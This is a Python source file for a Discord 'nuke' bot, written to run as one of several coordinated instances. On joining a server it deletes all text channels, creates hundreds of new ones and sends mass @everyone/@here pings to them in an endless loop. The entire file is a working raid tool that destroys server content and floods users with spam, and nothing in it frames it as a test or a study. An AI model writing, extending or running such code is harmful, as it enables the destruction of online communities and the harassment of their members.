"""
super_nuke.py — Super Nuke (MAX SPEED)
"""

import asyncio
import discord
import os
import random

BOT_TOKEN = os.environ["BOT_TOKEN"]
BOT_INDEX = int(os.environ.get("BOT_INDEX", "0"))
BOT_COUNT = int(os.environ.get("BOT_COUNT", "5"))
TOTAL_CHANNELS = 250
RAW_MSGS = os.environ.get("BOT_MESSAGES", "@everyone @here NUKE").split("||")
PING_MESSAGES = [m.strip() for m in RAW_MSGS if m.strip()]
if not PING_MESSAGES:
    PING_MESSAGES = ["@everyone @here SUPER NUKE"]

CHANNELS_PER_BOT = TOTAL_CHANNELS // BOT_COUNT
START_IDX = BOT_INDEX * CHANNELS_PER_BOT
END_IDX = START_IDX + CHANNELS_PER_BOT

intents = discord.Intents.default()
intents.guilds = True
intents.messages = True
intents.message_content = True

bot = discord.Client(intents=intents)
TAG = f"[SN-Bot{BOT_INDEX+1}]"
total_pings = 0


@bot.event
async def on_ready():
    print(f"{TAG} Ready - {bot.user}")
    for guild in bot.guilds:
        print(f"{TAG} Nuking...")
        
        # Delete all channels
        await asyncio.gather(*[ch.delete() for ch in guild.channels if isinstance(ch, discord.TextChannel)], return_exceptions=True)
        await asyncio.sleep(1)
        
        # Create my channels fast
        my_channels = []
        for i in range(START_IDX, END_IDX):
            try:
                ch = await guild.create_text_channel(f"snuke-{i}")
                my_channels.append(ch)
            except:
                await asyncio.sleep(0.2)
        print(f"{TAG} Created {len(my_channels)} channels")
        
        # SPAM FULL SPEED - send to ALL channels in a batch
        while True:
            try:
                # Send one message to every channel simultaneously
                msg = random.choice(PING_MESSAGES)
                await asyncio.gather(
                    *(ch.send(msg) for ch in my_channels),
                    return_exceptions=True
                )
                global total_pings
                total_pings += len(my_channels)
                if total_pings % 500 == 0:
                    print(f"{TAG} {total_pings} pings sent")
            except:
                await asyncio.sleep(0.5)


@bot.event
async def on_guild_channel_create(channel):
    if isinstance(channel, discord.TextChannel) and channel.guild:
        try:
            await channel.send(random.choice(PING_MESSAGES))
            global total_pings
            total_pings += 1
        except:
            pass


if __name__ == "__main__":
    print(f"{TAG} Initializing Super Nuke ({BOT_INDEX+1}/{BOT_COUNT})")
    bot.run(BOT_TOKEN)